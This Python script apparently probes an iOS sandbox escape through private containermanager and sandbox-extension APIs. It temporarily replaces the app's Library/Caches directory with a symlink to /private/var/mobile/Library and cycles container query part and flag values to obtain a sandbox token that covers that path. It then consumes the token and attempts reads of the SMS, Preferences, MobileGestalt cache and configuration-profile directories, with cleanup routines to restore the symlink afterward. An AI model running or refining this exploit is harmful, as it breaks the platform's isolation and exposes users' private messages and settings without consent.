#!/usr/bin/env python3
"""mg_probe.py v3.5 — skip part>=4, self-heal symlink, test stage 10"""
import ctypes, errno, os, sys

try:
    import faulthandler
    _fh = open(os.path.expanduser("~/Documents/faulthandler.log"), "w")
    faulthandler.enable(file=_fh)
except Exception:
    pass

LIB = "/private/var/mobile/Library"
CF  = "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache/Library/Caches/ConfigurationFiles"
CF2 = "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.configurationprofiles/Library/ConfigurationProfiles"

cm   = ctypes.CDLL('/usr/lib/system/libsystem_containermanager.dylib')
xpc  = ctypes.CDLL('/usr/lib/system/libxpc.dylib')
libc = ctypes.CDLL('libSystem.dylib')

libc.sandbox_extension_consume.restype  = ctypes.c_int64
libc.sandbox_extension_consume.argtypes = [ctypes.c_char_p]
libc.sandbox_extension_release.restype  = ctypes.c_int
libc.sandbox_extension_release.argtypes = [ctypes.c_int64]
libc.free.argtypes                      = [ctypes.c_void_p]

xpc.xpc_array_create.restype        = ctypes.c_void_p
xpc.xpc_array_create.argtypes       = [ctypes.c_void_p, ctypes.c_size_t]
xpc.xpc_string_create.restype       = ctypes.c_void_p
xpc.xpc_string_create.argtypes      = [ctypes.c_char_p]
xpc.xpc_array_append_value.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
xpc.xpc_release.argtypes            = [ctypes.c_void_p]

cm.container_query_create.restype                 = ctypes.c_void_p
cm.container_query_create.argtypes                = []
cm.container_query_set_class.argtypes             = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
cm.container_query_operation_set_part.argtypes    = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_operation_set_flags.argtypes   = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_get_single_result.restype      = ctypes.c_void_p
cm.container_query_get_single_result.argtypes     = [ctypes.c_void_p]
cm.container_query_free.argtypes                  = [ctypes.c_void_p]
cm.container_object_get_path.restype              = ctypes.c_char_p
cm.container_object_get_path.argtypes             = [ctypes.c_void_p]
cm.container_copy_sandbox_token.restype           = ctypes.c_void_p
cm.container_copy_sandbox_token.argtypes          = [ctypes.c_void_p]
cm.container_object_free.argtypes                 = [ctypes.c_void_p]


def q(klass, groups=None, part=None, flags=None):
    qq = cm.container_query_create()
    if not qq:
        return None, None, "qq=NULL"
    cm.container_query_set_class(qq, klass)
    if groups is not None:
        arr = xpc.xpc_array_create(None, 0)
        for g in groups:
            sv = xpc.xpc_string_create(g.encode())
            xpc.xpc_array_append_value(arr, sv)
            xpc.xpc_release(sv)
        cm.container_query_set_group_identifiers(qq, arr)
        xpc.xpc_release(arr)
    if part is not None:
        cm.container_query_operation_set_part(qq, part)
    if flags is not None:
        cm.container_query_operation_set_flags(qq, flags)
    obj = cm.container_query_get_single_result(qq)
    if not obj:
        cm.container_query_free(qq)
        return None, None, "NULL"
    p = cm.container_object_get_path(obj)
    t = cm.container_copy_sandbox_token(obj)
    if p is None:
        path = None
    elif isinstance(p, bytes):
        path = p.decode(errors="replace")
    else:
        path = ctypes.string_at(p).decode(errors="replace")
    tok = None
    if t:
        try:
            tok = ctypes.string_at(t).decode(errors="replace")
        finally:
            libc.free(t)
    cm.container_object_free(obj)
    cm.container_query_free(qq)
    return path, tok, None


def mark(s):
    print("[pid=%d] %s" % (os.getpid(), s), flush=True)


def s0_diag():
    mark("s0_diag")
    print("  python: %s" % ".".join(str(x) for x in sys.version_info[:3]), flush=True)
    print("  cwd: %s" % os.getcwd(), flush=True)
    print("  uid: %d" % os.getuid(), flush=True)


def s1_selfheal():
    mark("s1_selfheal: check dangling symlink from previous crash")
    base = os.getcwd()
    if "/Data/Application/" not in base:
        for p in ["/private/var/mobile/Containers/Data/Application"]:
            try:
                for name in os.listdir(p):
                    cand = os.path.join(p, name, "Library", "Caches")
                    if os.path.islink(cand):
                        t = os.readlink(cand)
                        if "Library" in t and not t.endswith("/Caches"):
                            print("  FOUND dangling: %s -> %s" % (cand, t), flush=True)
                            bak = cand + ".probe_bak"
                            os.unlink(cand)
                            if os.path.lexists(bak):
                                os.rename(bak, cand)
                                print("  restored from bak", flush=True)
                            else:
                                os.makedirs(cand, exist_ok=True)
                                print("  recreated empty Caches", flush=True)
            except OSError as e:
                print("  scan error: %s" % e, flush=True)
    else:
        lib = os.path.join(base, "Library")
        caches = os.path.join(lib, "Caches")
        bak = caches + ".probe_bak"
        if os.path.islink(caches):
            t = os.readlink(caches)
            print("  islink=True target=%s" % t, flush=True)
            if "Library" in t and not t.endswith("/Caches"):
                os.unlink(caches)
                if os.path.lexists(bak):
                    os.rename(bak, caches)
                    print("  restored from bak", flush=True)
                else:
                    os.makedirs(caches, exist_ok=True)
                    print("  recreated empty Caches", flush=True)
        else:
            print("  no dangling symlink", flush=True)


def s2_stat():
    mark("s2_stat: baseline")
    for p, lbl in [(LIB, "LIB"), (CF, "CF"), (CF2, "CF2")]:
        try:
            st = os.stat(p)
            print("  OK %s size=%d dir=%s" % (lbl, st.st_size, os.path.isdir(p)), flush=True)
        except OSError as e:
            print("  ERR %s errno=%d (%s)" % (lbl, e.errno, errno.errorcode.get(e.errno, "?")), flush=True)


def s3_stage10():
    mark("s3_stage10: class=7 part=0 flags=0x900000000 (previously untested)")
    p, t, e = q(7, groups=["group.libterm"], part=0, flags=0x900000000)
    print("  path=%s tok=%d err=%s" % (p, len(t) if t else 0, e or ""), flush=True)


def s4_symlink_safe():
    mark("s4_symlink_safe: symlink + parts 0-3 only (NO part=4)")
    cwd = os.getcwd()
    if "/Data/Application/" not in cwd:
        print("  cwd not in APP_DATA: %s" % cwd, flush=True)
        return
    caches = os.path.join(cwd, "Library", "Caches")
    bak = caches + ".probe_bak"
    os.makedirs(os.path.dirname(caches), exist_ok=True)
    if os.path.lexists(bak):
        os.unlink(bak)
    if os.path.islink(caches):
        os.unlink(caches)
    if not os.path.exists(caches):
        os.makedirs(caches)

    tok = None
    try:
        os.rename(caches, bak)
        os.symlink(LIB, caches)
        print("  symlink: %s -> %s" % (caches, LIB), flush=True)
        for part in [0, 1, 2, 3]:
            for flags in [0x8100000000, 0x900000001, 0x900000000]:
                p, t, e = q(7, groups=["group.libterm"], part=part, flags=flags)
                tl = len(t) if t else 0
                tp = [x for x in (t or "").split(";") if x.startswith("/")]
                match = any(LIB in x for x in tp)
                print("  part=%d flags=%s tok=%d paths=%s%s" % (
                    part, hex(flags), tl, tp[:1], " <-- MATCH" if match else ""), flush=True)
                if match:
                    tok = t
                    break
            if tok:
                break
    finally:
        if os.path.islink(caches):
            os.unlink(caches)
        if os.path.lexists(bak):
            os.rename(bak, caches)
        print("  restored", flush=True)
    return tok


def s5_consume(tok):
    mark("s5_consume: consume + mobile/Library read/write")
    if not tok:
        print("  no token to consume", flush=True)
        return
    h = libc.sandbox_extension_consume(tok.encode())
    print("  consume -> handle=%d" % h, flush=True)
    if h < 0:
        return
    for p, lbl in [(LIB, "LIB"), (LIB + "/Caches", "LIB/Caches"),
                   (LIB + "/Preferences", "LIB/Preferences"),
                   (LIB + "/SMS", "LIB/SMS"), (CF, "CF"), (CF2, "CF2")]:
        try:
            with open(p, "rb") as f:
                f.read(1)
            print("  READ OK  %s" % lbl, flush=True)
        except OSError as e:
            print("  READ ERR %s errno=%d (%s)" % (lbl, e.errno, errno.errorcode.get(e.errno, "?")), flush=True)
    libc.sandbox_extension_release(h)
    print("  released %d" % h, flush=True)


STAGES = {
    "0": s0_diag,
    "1": s1_selfheal,
    "2": s2_stat,
    "3": s3_stage10,
    "4": s4_symlink_safe,
    "5": s5_consume,
}

if __name__ == "__main__":
    print("=" * 60, flush=True)
    print("v3.5 — safe ranges only (NO part>=4)", flush=True)
    print("=" * 60, flush=True)

    if "--stage" in sys.argv:
        idx = sys.argv.index("--stage")
        which = sys.argv[idx + 1] if idx + 1 < len(sys.argv) else "all"
        if which == "all":
            for n in ["0", "1", "2", "3"]:
                STAGES[n]()
        elif which in STAGES:
            if which == "5":
                print("stage 5 requires token — use 'all' instead", flush=True)
            else:
                STAGES[which]()
        else:
            print("unknown stage: %s (valid: %s)" % (which, ",".join(sorted(STAGES))), flush=True)
            sys.exit(2)
    else:
        for n in ["0", "1", "2", "3"]:
            STAGES[n]()
        tok = s4_symlink_safe()
        s5_consume(tok)
    print("\n=== DONE ===", flush=True)